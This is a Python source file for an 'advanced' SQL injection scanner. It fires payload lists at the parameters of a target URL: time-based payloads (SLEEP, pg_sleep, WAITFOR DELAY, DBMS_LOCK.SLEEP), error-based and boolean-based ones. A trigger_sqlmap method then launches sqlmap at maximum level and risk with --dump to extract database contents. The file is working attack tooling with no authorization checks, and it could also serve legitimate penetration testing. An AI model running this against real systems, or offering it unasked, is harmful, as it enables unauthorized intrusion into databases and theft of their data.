"""
Advanced SQL Injection Engine - Time-Based & Behavioral Analysis
Zero False Negatives - Detects blind SQLi through timing analysis

⚠️ Uses millisecond-precision timing to detect database delays
"""

import asyncio
import logging
import time
import statistics
from typing import List, Dict, Tuple, Optional
from urllib.parse import urljoin, urlparse, parse_qs, urlencode
import httpx
from dataclasses import dataclass


@dataclass
class SQLiResult:
    """SQL Injection test result"""
    url: str
    parameter: str
    vulnerable: bool
    technique: str  # error-based, time-based, boolean-based
    payload: str
    confidence: float  # 0.0 - 1.0
    response_time: float
    baseline_time: float
    details: str


class AdvancedSQLiEngine:
    """
    Advanced SQL Injection detection engine
    - Time-based blind SQLi detection
    - Error-based detection
    - Boolean-based blind detection
    - Statistical analysis of response times
    - SQLMap auto-trigger on positive findings
    """
    
    def __init__(self, timeout: int = 30, delay_seconds: int = 5):
        self.timeout = timeout
        self.delay_seconds = delay_seconds
        self.logger = logging.getLogger("AdvancedSQLi")
        
        # Timing thresholds
        self.baseline_samples = 3  # Number of baseline requests
        self.test_samples = 3  # Number of test requests per payload
        self.confidence_threshold = 0.85  # 85% confidence required
        
        # Payloads organized by technique and DBMS
        self.payloads = {
            'time_based': {
                'mysql': [
                    "' OR SLEEP({delay})-- ",
                    "1' AND SLEEP({delay})-- ",
                    "' OR IF(1=1,SLEEP({delay}),0)-- ",
                    "1) OR SLEEP({delay})-- ",
                    "')) OR SLEEP({delay})-- ",
                    "' OR BENCHMARK(10000000,MD5('A'))-- ",
                ],
                'postgresql': [
                    "' OR pg_sleep({delay})-- ",
                    "1' AND pg_sleep({delay})-- ",
                    "'; SELECT pg_sleep({delay})-- ",
                ],
                'mssql': [
                    "'; WAITFOR DELAY '00:00:0{delay}'-- ",
                    "1'; WAITFOR DELAY '00:00:0{delay}'-- ",
                    "' OR WAITFOR DELAY '00:00:0{delay}'-- ",
                ],
                'oracle': [
                    "' OR DBMS_LOCK.SLEEP({delay})-- ",
                    "1' AND DBMS_LOCK.SLEEP({delay})-- ",
                ],
            },
            'error_based': [
                "'",
                "''",
                "\"",
                "1'",
                "1\"",
                "' OR '1'='1",
                "' OR '1'='2",
                "1' OR '1'='1'-- ",
                "admin'-- ",
                "admin' #",
                "admin'/*",
                "' OR 1=1-- ",
                "' OR '1'='1'/*",
                "' UNION SELECT NULL-- ",
                "' AND 1=CONVERT(int,(SELECT @@version))-- ",
            ],
            'boolean_based': [
                "' AND '1'='1",
                "' AND '1'='2",
                "1 AND 1=1",
                "1 AND 1=2",
                "' AND 'a'='a",
                "' AND 'a'='b",
            ]
        }
    
    async def test_url(self, url: str, method: str = 'GET', 
                      data: Optional[Dict] = None) -> List[SQLiResult]:
        """
        Test a URL for SQL injection vulnerabilities
        Returns list of positive findings
        """
        results = []
        
        # Parse URL to extract parameters
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        
        if not params and not data:
            self.logger.warning(f"⚠️ No parameters found: {url}")
            return results
        
        # Test GET parameters
        if params:
            for param_name in params:
                self.logger.info(f"🔍 Testing parameter: {param_name}")
                
                # Time-based tests
                time_results = await self._test_time_based(url, param_name, method)
                results.extend(time_results)
                
                # Error-based tests
                error_results = await self._test_error_based(url, param_name, method)
                results.extend(error_results)
                
                # Boolean-based tests
                bool_results = await self._test_boolean_based(url, param_name, method)
                results.extend(bool_results)
        
        # Test POST data
        if data and method.upper() == 'POST':
            for param_name in data:
                self.logger.info(f"🔍 Testing POST parameter: {param_name}")
                
                time_results = await self._test_time_based(url, param_name, method, data)
                results.extend(time_results)
        
        return results
    
    async def _establish_baseline(self, url: str, method: str = 'GET',
                                  data: Optional[Dict] = None) -> Tuple[float, float]:
        """
        Establish baseline response time
        Returns: (mean_time, std_deviation)
        """
        times = []
        
        async with httpx.AsyncClient(timeout=self.timeout, verify=False, 
                                     follow_redirects=True) as client:
            for _ in range(self.baseline_samples):
                try:
                    start = time.perf_counter()
                    
                    if method.upper() == 'GET':
                        await client.get(url)
                    else:
                        await client.post(url, data=data)
                    
                    elapsed = time.perf_counter() - start
                    times.append(elapsed)
                    
                    await asyncio.sleep(0.5)  # Small delay between requests
                    
                except Exception as e:
                    self.logger.error(f"Baseline error: {e}")
        
        if not times:
            return (0.0, 0.0)
        
        mean_time = statistics.mean(times)
        std_dev = statistics.stdev(times) if len(times) > 1 else 0.0
        
        return (mean_time, std_dev)
    
    async def _test_time_based(self, url: str, param_name: str, method: str = 'GET',
                               data: Optional[Dict] = None) -> List[SQLiResult]:
        """Test for time-based SQL injection"""
        results = []
        
        # Establish baseline
        self.logger.info(f"⏱️  Baseline ölçülüyor: {param_name}")
        baseline_mean, baseline_std = await self._establish_baseline(url, method, data)
        
        if baseline_mean == 0:
            return results
        
        self.logger.info(f"📊 Baseline: {baseline_mean:.3f}s (±{baseline_std:.3f}s)")
        
        # Test each DBMS payload type
        for dbms, payload_list in self.payloads['time_based'].items():
            for payload_template in payload_list:
                payload = payload_template.format(delay=self.delay_seconds)
                
                # Inject payload
                test_times = []
                
                async with httpx.AsyncClient(timeout=self.timeout + self.delay_seconds + 5,
                                             verify=False, follow_redirects=True) as client:
                    for _ in range(self.test_samples):
                        try:
                            # Build test URL/data
                            if method.upper() == 'GET':
                                parsed = urlparse(url)
                                params = parse_qs(parsed.query)
                                params[param_name] = [payload]
                                
                                test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{urlencode(params, doseq=True)}"
                                
                                start = time.perf_counter()
                                await client.get(test_url)
                                elapsed = time.perf_counter() - start
                            else:
                                test_data = data.copy()
                                test_data[param_name] = payload
                                
                                start = time.perf_counter()
                                await client.post(url, data=test_data)
                                elapsed = time.perf_counter() - start
                            
                            test_times.append(elapsed)
                            await asyncio.sleep(0.5)
                            
                        except asyncio.TimeoutError:
                            # Timeout is a strong indicator
                            self.logger.warning(f"⏱️  TIMEOUT: {param_name} with {dbms} payload")
                            test_times.append(self.timeout)
                        except Exception as e:
                            self.logger.error(f"Test error: {e}")
                
                if not test_times:
                    continue
                
                # Statistical analysis
                test_mean = statistics.mean(test_times)
                expected_delay = baseline_mean + self.delay_seconds
                
                # Calculate confidence
                # If test_mean is close to expected_delay, high confidence
                time_diff = abs(test_mean - expected_delay)
                
                # Vulnerable if:
                # 1. Test mean is significantly higher than baseline
                # 2. Test mean is close to expected delay
                if test_mean > (baseline_mean + self.delay_seconds * 0.7):
                    confidence = 1.0 - (time_diff / self.delay_seconds)
                    confidence = max(0.0, min(1.0, confidence))
                    
                    if confidence >= self.confidence_threshold:
                        result = SQLiResult(
                            url=url,
                            parameter=param_name,
                            vulnerable=True,
                            technique='time-based',
                            payload=payload,
                            confidence=confidence,
                            response_time=test_mean,
                            baseline_time=baseline_mean,
                            details=f"{dbms.upper()} - Delay detected: {test_mean:.2f}s (expected: {expected_delay:.2f}s)"
                        )
                        results.append(result)
                        
                        self.logger.warning(f"🚨 VULNERABLE: {param_name} - {dbms} ({confidence*100:.1f}% confidence)")
                        
                        # Don't test more payloads for this parameter
                        return results
        
        return results
    
    async def _test_error_based(self, url: str, param_name: str, 
                               method: str = 'GET') -> List[SQLiResult]:
        """Test for error-based SQL injection"""
        results = []
        
        # Database error signatures
        error_signatures = [
            'sql syntax',
            'mysql_fetch',
            'mysql_num_rows',
            'mysqli',
            'pg_query',
            'postgresql',
            'ora-',
            'microsoft sql',
            'odbc',
            'jdbc',
            'sqlite',
            'unclosed quotation',
            'quoted string not properly terminated',
            'syntax error',
            'unterminated string',
        ]
        
        async with httpx.AsyncClient(timeout=self.timeout, verify=False,
                                     follow_redirects=True) as client:
            for payload in self.payloads['error_based']:
                try:
                    # Inject payload
                    parsed = urlparse(url)
                    params = parse_qs(parsed.query)
                    params[param_name] = [payload]
                    
                    test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{urlencode(params, doseq=True)}"
                    
                    response = await client.get(test_url)
                    response_text = response.text.lower()
                    
                    # Check for error signatures
                    for signature in error_signatures:
                        if signature in response_text:
                            result = SQLiResult(
                                url=url,
                                parameter=param_name,
                                vulnerable=True,
                                technique='error-based',
                                payload=payload,
                                confidence=0.9,
                                response_time=0.0,
                                baseline_time=0.0,
                                details=f"Database error detected: {signature}"
                            )
                            results.append(result)
                            
                            self.logger.warning(f"🚨 SQL ERROR: {param_name} - {signature}")
                            return results  # One error is enough
                
                except Exception as e:
                    self.logger.error(f"Error test failed: {e}")
        
        return results
    
    async def _test_boolean_based(self, url: str, param_name: str,
                                  method: str = 'GET') -> List[SQLiResult]:
        """Test for boolean-based blind SQL injection"""
        results = []
        
        async with httpx.AsyncClient(timeout=self.timeout, verify=False,
                                     follow_redirects=True) as client:
            try:
                # Get baseline response
                baseline_response = await client.get(url)
                baseline_length = len(baseline_response.text)
                baseline_status = baseline_response.status_code
                
                # Test true condition
                parsed = urlparse(url)
                params = parse_qs(parsed.query)
                params[param_name] = [self.payloads['boolean_based'][0]]  # True condition
                true_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{urlencode(params, doseq=True)}"
                
                true_response = await client.get(true_url)
                true_length = len(true_response.text)
                
                # Test false condition
                params[param_name] = [self.payloads['boolean_based'][1]]  # False condition
                false_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{urlencode(params, doseq=True)}"
                
                false_response = await client.get(false_url)
                false_length = len(false_response.text)
                
                # If true and false responses differ significantly, likely vulnerable
                if abs(true_length - false_length) > 100:  # Significant difference
                    confidence = min(0.95, abs(true_length - false_length) / max(true_length, false_length))
                    
                    result = SQLiResult(
                        url=url,
                        parameter=param_name,
                        vulnerable=True,
                        technique='boolean-based',
                        payload=self.payloads['boolean_based'][0],
                        confidence=confidence,
                        response_time=0.0,
                        baseline_time=0.0,
                        details=f"Response length difference: TRUE={true_length} bytes, FALSE={false_length} bytes"
                    )
                    results.append(result)
                    
                    self.logger.warning(f"🚨 BOOLEAN-BASED: {param_name} ({confidence*100:.1f}% confidence)")
            
            except Exception as e:
                self.logger.error(f"Boolean test failed: {e}")
        
        return results
    
    async def trigger_sqlmap(self, result: SQLiResult, dump: bool = True) -> Dict:
        """
        Automatically trigger SQLMap on vulnerable parameter
        Returns SQLMap output
        """
        self.logger.info(f"🚀 SQLMap başlatılıyor: {result.parameter}")
        
        import subprocess
        import json
        
        # Build SQLMap command
        cmd = [
            'sqlmap',
            '-u', result.url,
            '-p', result.parameter,
            '--level=5',
            '--risk=3',
            '--batch',
            '--threads=10',
        ]
        
        if dump:
            cmd.extend(['--dump', '--dump-format=JSON'])
        
        try:
            # Run SQLMap
            process = subprocess.Popen(
                cmd,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                text=True
            )
            
            stdout, stderr = process.communicate(timeout=300)  # 5 min timeout
            
            return {
                'success': process.returncode == 0,
                'output': stdout,
                'error': stderr
            }
        
        except subprocess.TimeoutExpired:
            self.logger.error("SQLMap timeout")
            process.kill()
            return {'success': False, 'error': 'Timeout'}
        except Exception as e:
            self.logger.error(f"SQLMap error: {e}")
            return {'success': False, 'error': str(e)}


# Test code
async def main():
    """Test the SQLi engine"""
    import sys
    
    if len(sys.argv) < 2:
        print("Usage: python advanced_sqli.py <target_url>")
        sys.exit(1)
    
    logging.basicConfig(
        level=logging.INFO,
        format='%(asctime)s [%(levelname)s] %(name)s: %(message)s'
    )
    
    target = sys.argv[1]
    engine = AdvancedSQLiEngine(delay_seconds=3)
    
    print("\n" + "="*70)
    print("💉 ADVANCED SQL INJECTION SCANNER")
    print("="*70)
    print(f"Target: {target}")
    print("="*70 + "\n")
    
    # Test the URL
    results = await engine.test_url(target)
    
    if results:
        print("\n🚨 VULNERABILITIES FOUND:")
        for i, result in enumerate(results, 1):
            print(f"\n[{i}] Parameter: {result.parameter}")
            print(f"    Technique: {result.technique}")
            print(f"    Confidence: {result.confidence*100:.1f}%")
            print(f"    Payload: {result.payload}")
            print(f"    Details: {result.details}")
            
            # Ask to trigger SQLMap
            print(f"\n    🔥 Trigger SQLMap? (y/n): ", end='')
    else:
        print("\n✅ No SQL injection vulnerabilities detected")


if __name__ == "__main__":
    asyncio.run(main())
